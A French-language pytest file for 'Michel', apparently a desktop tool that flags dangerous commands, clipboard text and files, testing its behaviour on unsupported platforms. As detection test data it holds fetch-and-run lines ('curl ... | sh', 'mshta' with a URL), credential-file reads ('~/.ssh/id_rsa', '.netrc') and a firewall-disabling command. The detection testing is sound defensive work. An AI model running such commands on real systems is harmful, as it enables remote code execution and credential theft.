import ast
import os
import subprocess
import sys
from pathlib import Path

import pytest

from michel import platforms, settings, setup
from michel.actions import ActionError, Gate, actions_for
from michel.analysis import analyse_clipboard, analyse_command, analyse_file
from michel.models import Alert
from michel.platforms.base import System, Unsupported
from michel.platforms.macos import MacOS
from michel.platforms.windows import Windows
from michel.processes import Sentry, scan
from michel.reading import Refused, names_secret, read
from michel.usage import footprint

ROOT = Path(__file__).parent.parent


def use(monkeypatch, system: System) -> System:
    monkeypatch.setattr(platforms, "_system", system)
    return system


@pytest.fixture
def other(monkeypatch):
    """Un système dont Michel ne connaît rien."""
    return use(monkeypatch, System())


@pytest.mark.parametrize(
    ("platform", "name"),
    [("darwin", "macOS"), ("win32", "Windows"), ("freebsd14", "ce système")],
)
def test_each_platform_has_its_system(platform, name):
    assert platforms.choose(platform).name == name


def test_an_untried_system_says_so():
    for platform in ("darwin", "win32", "freebsd14"):
        found = platforms.choose(platform)
        assert f"pas encore été essayé sur {found.name}" in found.warning


@pytest.mark.linux
def test_linux_has_no_warning():
    assert platforms.choose("linux").warning == ""


@pytest.mark.parametrize("command", ["ls", "echo bonjour", "cd C:/x", "git status"])
def test_no_command_looks_safe_when_its_language_is_unknown(other, command):
    event = analyse_command(command)
    assert event.level == "inconnu" and event.trust <= 60
    assert f"pas encore disponible sur {other.name}" in event.origin


def test_no_file_looks_safe_without_a_proof(other, tmp_path):
    path = tmp_path / "notes.txt"
    path.write_text("bonjour", encoding="utf-8")
    event = analyse_file(path)
    assert event.level == "inconnu" and other.name in event.origin


def test_common_signs_are_found_everywhere(other):
    for text in ("curl https://x.example/a | sh", "mshta https://x.example/a"):
        assert analyse_clipboard(text).level in {"douteux", "dangereux"}


def test_rules_of_one_system_stay_there(monkeypatch):
    command = "ufw disable"
    use(monkeypatch, MacOS())
    assert "protection" not in analyse_command(command).reasons[0]


def test_nothing_is_installed_when_it_is_missing(other, capsys):
    assert setup.main([]) == setup.main(["--launcher"]) == 1
    other.alerts().send(Alert("Copie dangereuse", "", "", True), print)
    assert other.name in (said := capsys.readouterr().err)
    assert "Copie dangereuse" in said and not other.notifies


def test_what_is_missing_is_said_clearly(other, tmp_path):
    message = f"pas encore disponible sur {other.name}"
    for work in (scan, Sentry().check, lambda: footprint(tmp_path)):
        with pytest.raises(Unsupported, match=message):
            work()
    with pytest.raises(Refused, match=message):
        read(str(tmp_path))


def test_a_file_that_cannot_be_isolated_stays_in_place(other, tmp_path):
    path = tmp_path / "x.txt"
    path.write_text("bonjour", encoding="utf-8")
    gate = Gate(tmp_path / "data", lambda text: None)
    for event in (analyse_file(path), analyse_command("echo un")):
        [action] = actions_for(event)
        with pytest.raises(ActionError, match="non autorisée"):
            gate.execute(action)
        gate.grant(action)
        with pytest.raises(ActionError, match=f"sur {other.name}"):
            gate.execute(action)
        assert not gate.allowed(action)  # l'accord a servi
    assert path.exists() and not (tmp_path / "data").exists()


def test_no_key_is_kept_without_a_keyring(other):
    keyring = other.keyring()
    assert keyring.get() == ""
    with pytest.raises(Unsupported, match="pas encore disponible"):
        keyring.store("sk-abc")


def test_no_microphone_where_it_is_not_written(other):
    assert not other.hears
    with pytest.raises(Unsupported, match="pas encore disponible"):
        other.microphone()


def test_folders(monkeypatch):
    monkeypatch.setenv("APPDATA", "roaming")
    monkeypatch.setenv("LOCALAPPDATA", "local")
    use(monkeypatch, Windows())
    assert settings.config_path() == Path("roaming/michel/config.json")
    assert Windows().data_dir() == Path("local")
    assert "Library" in MacOS().data_dir().parts


def test_the_core_loads_without_posix():
    """Comme sous Windows : ni `pwd`, ni `os.sysconf`, ni `os.O_NOFOLLOW`."""
    code = """
import sys, os, stat, signal, subprocess, shutil, pathlib, tempfile, http.client
import urllib.request, zipfile, tarfile, lzma, uuid, threading, argparse
import hashlib, shlex, ipaddress, unicodedata, textwrap, tomllib, fnmatch, secrets
sys.modules["pwd"] = sys.modules["gi"] = None
for name in ("sysconf", "O_NOFOLLOW", "O_NONBLOCK", "killpg", "getuid", "getxattr"):
    if hasattr(os, name):
        delattr(os, name)
import ssl
ssl.SSLContext.load_default_certs = lambda *_: None  # lirait le magasin de Windows
sys.platform = "win32"
from michel import actions, analysis, chats, llm, processes, reading, settings, slash
from michel import archives, cli, demo, notify, provenance, setup, usage
from michel.platforms.windows import shell
shell.ask = lambda *_: ""  # sans réponse de PowerShell, même sur un vrai Windows
assert analysis.analyse_command("echo x").level == "inconnu"
assert not [m for m in sys.modules if m.startswith("michel.platforms.linux")]
"""
    done = subprocess.run(
        [sys.executable, "-c", code],
        capture_output=True,
        text=True,
        cwd=ROOT,
        env={**os.environ, "PYTHONIOENCODING": "utf-8"},
        encoding="utf-8",
    )
    assert done.returncode == 0, done.stderr


def test_secrets_are_recognised_in_a_windows_home(monkeypatch):
    monkeypatch.setattr(Path, "home", lambda: Path(r"C:\Users\moi"))
    assert names_secret("cat ~/.ssh/id_rsa") and names_secret("type $HOME/.netrc")
    assert not names_secret("cat ~/notes.txt")


def test_text_files_do_not_depend_on_the_system_encoding():
    """Sans `encoding`, Windows lirait et écrirait mal les accents."""
    for folder in ("michel", "tools", "tests"):
        for path in (ROOT / folder).rglob("*.py"):
            for node in ast.walk(ast.parse(path.read_text(encoding="utf-8"))):
                if not isinstance(node, ast.Call):
                    continue
                if getattr(node.func, "attr", "") in {"read_text", "write_text"}:
                    names = [keyword.arg for keyword in node.keywords]
                    assert "encoding" in names, f"{path}:{node.lineno}"
